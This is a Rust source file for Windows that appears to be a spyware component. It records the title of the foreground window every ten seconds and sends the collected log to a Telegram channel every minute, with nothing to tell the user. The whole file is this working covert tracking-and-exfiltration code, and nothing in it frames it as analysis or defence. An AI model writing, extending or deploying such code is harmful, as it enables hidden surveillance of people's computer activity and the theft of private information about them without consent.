use std::sync::{Arc, Mutex};
use std::thread;
use std::time::Duration;
use windows::Win32::UI::WindowsAndMessaging::{GetForegroundWindow, GetWindowTextW};
use reqwest::blocking::Client;
use crate::telegram::send_message;

pub fn start_window_tracker(client: Client) {
    let buffer = Arc::new(Mutex::new(String::new()));
    let buf_clone = Arc::clone(&buffer);

    // tracker thread — logs active window title every 10s
    thread::spawn(move || loop {
        unsafe {
            let hwnd = GetForegroundWindow();
            if hwnd.0 != 0 {
                let mut title = [0u16; 512];
                let len = GetWindowTextW(hwnd, &mut title);
                if len > 0 {
                    let title_str = String::from_utf16_lossy(&title[..len as usize]);
                    let ts = std::time::SystemTime::now()
                        .duration_since(std::time::UNIX_EPOCH)
                        .unwrap_or_default()
                        .as_secs();
                    let mut buf = buf_clone.lock().unwrap();
                    buf.push_str(&format!("[{}] {}\n", ts, title_str));
                }
            }
        }
        thread::sleep(Duration::from_secs(10));
    });

    // sender thread — sends buffer every 60s
    thread::spawn(move || loop {
        thread::sleep(Duration::from_secs(60));
        let mut buf = buffer.lock().unwrap();
        if !buf.is_empty() {
            let text = format!("Active windows:\n{}", *buf);
            let _ = send_message(&client, &text);
            buf.clear();
        }
    });
}
